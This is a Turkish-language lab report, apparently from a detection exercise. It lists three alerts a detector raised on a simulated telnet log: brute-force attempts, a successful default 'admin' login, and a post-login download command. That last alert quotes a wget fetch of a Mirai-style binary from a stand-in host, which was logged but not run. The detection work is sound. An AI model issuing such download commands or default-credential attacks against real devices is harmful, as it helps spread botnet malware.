# Gün 5 – Tespit Alarm Çıktıları (Metin Kanıtı)

Kaynak komut: `py detector.py --input logs/auth.log`

Araç, Gün 5 tekrarında aşağıdaki üç JSON alarmını üretmiştir. Aşağıdaki özet, PowerShell ekran görüntüsündeki çıktının okunabilir metin dökümüdür.

## 1. TELNET_BRUTE_FORCE

- `timestamp`: `2026-12-25T09:26:17.822430Z`
- `source`: `172.23.0.3`
- `rule_name`: `TELNET_BRUTE_FORCE`
- `attack_technique_id`: `T1110.001`
- `severity`: `medium`
- `evidence`: Aynı kaynak ve `telnet-simulator` hizmetinden gelen `auth_failed` olayları (`root` ve `user`).

## 2. DEFAULT_ACCOUNT_SUCCESS

- `timestamp`: `2026-12-25T09:26:18.827689Z`
- `source`: `172.23.0.3`
- `rule_name`: `DEFAULT_ACCOUNT_SUCCESS`
- `attack_technique_id`: `T1078.001`
- `severity`: `high`
- `evidence`: Aynı kaynak IP'deki önceki iki `auth_failed` olayı ve `admin` hesabıyla `auth_success`.

## 3. POST_LOGIN_DOWNLOAD_COMMAND

- `timestamp`: `2026-12-25T09:26:18.830579Z`
- `source`: `172.23.0.3`
- `rule_name`: `POST_LOGIN_DOWNLOAD_COMMAND`
- `attack_technique_id`: `T1105` (davranış benzerliği)
- `severity`: `high`
- `evidence`: `wget http://firmware.invalid/mirai-demo.bin`
- `executed`: `false`
- `network_request_made`: `false`

**Sonuç:** Üç alarmın tamamı üretilmiştir. İndirme komutu yalnızca loglanmıştır; çalıştırılmamış ve ağ isteği yapılmamıştır.
